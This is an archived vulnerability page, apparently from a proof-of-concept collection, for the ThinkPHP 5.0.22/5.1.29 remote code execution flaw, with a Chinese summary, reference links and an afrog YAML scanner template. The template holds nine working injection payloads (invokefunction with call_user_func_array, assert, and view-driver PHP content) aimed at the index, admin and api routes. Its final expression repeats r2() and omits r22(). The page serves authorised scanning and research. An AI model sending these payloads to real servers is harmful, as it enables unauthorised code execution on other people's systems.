---
title: 'thinkphp-5022-5129-rce: ThinkPHP 5.0.22 RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5022-5129-rce.yaml
biupoc_url: https://poc.biu.life/ti/OkqVu_04ULqpnTr7fqZ8iB_b-qXncUSvRXrfj3E_Fpmcmg6869VXtTkNqeZ0MmXnFbYa2A_CYR8V67EKFltxZuk
references:
- https://beaglesecurity.com/blog/vulnerability/thinkphp-thinkphp-5-0-22rce.html
- https://www.exploit-db.com/exploits/46150
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://www.acunetix.com/vulnerabilities/web/thinkphp-v5-0-22-5-1-29-remote-code-execution-vulnerability/
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://threatprotect.qualys.com/2019/03/15/thinkphp-remote-code-execution-vulnerability/
- https://www.exploit-db.com/exploits/45978
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://blog.thinkphp.cn/869075
- https://y4er.com/posts/thinkphp5-rce/
- https://rushb.pro/article/tp5-rce
---

# thinkphp-5022-5129-rce: ThinkPHP 5.0.22 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OkqVu_04ULqpnTr7fqZ8iB_b-qXncUSvRXrfj3E_Fpmcmg6869VXtTkNqeZ0MmXnFbYa2A_CYR8V67EKFltxZuk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Thinkphp5 5.0.22/5.1.29 Remote Code Execution if the website doesn't have mandatory routing enabled (which is default).

## PoC

```yaml
id: thinkphp-5022-5129-rce

info:
  name: ThinkPHP 5.0.22 RCE
  author: zan8in
  severity: critical
  description: Thinkphp5 5.0.22/5.1.29 Remote Code Execution if the website doesn't have mandatory routing enabled (which is default).
  reference: 
    - https://github.com/vulhub/vulhub/tree/0a0bc719f9a9ad5b27854e92bc4dfa17deea25b4/thinkphp/5-rce

rules:
    r0:
        request:
            method: GET
            path: "/?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r1:
        request:
            method: GET
            path: "/?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r2:
        request:
            method: GET
            path: "/?s=/index/\\think\\view\\driver\\php/display&content=<?php%20phpinfo();?>"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r00:
        request:
            method: GET
            path: "/?s=/admin/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r11:
        request:
            method: GET
            path: "/?s=/admin/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r22:
        request:
            method: GET
            path: "/?s=/admin/\\think\\view\\driver\\php/display&content=<?php%20phpinfo();?>"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r000:
        request:
            method: GET
            path: "/?s=/api/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r111:
        request:
            method: GET
            path: "/?s=/api/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r222:
        request:
            method: GET
            path: "/?s=/api/\\think\\view\\driver\\php/display&content=<?php%20phpinfo();?>"
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
expression: r0() || r1() || r2() || r00() || r11() || r2() || r000() || r111() || r222()
```

独立文件：[`pocs/2025/2025_thinkphp-5022-5129-rce-thinkphp-5-0-22-rce.yaml`](../../pocs/2025/2025_thinkphp-5022-5129-rce-thinkphp-5-0-22-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5022-5129-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/thinkphp-thinkphp-5-0-22rce.html
- https://www.exploit-db.com/exploits/46150
- https://www.fortiguard.com/outbreak-alert/thinkphp-rce
- https://www.f5.com/labs/articles/threat-actors-rapidly-adopt-new-thinkphp-rce-exploit-to-spread-i
- https://www.acunetix.com/vulnerabilities/web/thinkphp-v5-0-22-5-1-29-remote-code-execution-vulnerability/
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5-rce/README.md
- https://threatprotect.qualys.com/2019/03/15/thinkphp-remote-code-execution-vulnerability/
- https://www.exploit-db.com/exploits/45978
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://blog.thinkphp.cn/869075
- https://y4er.com/posts/thinkphp5-rce/
- https://rushb.pro/article/tp5-rce
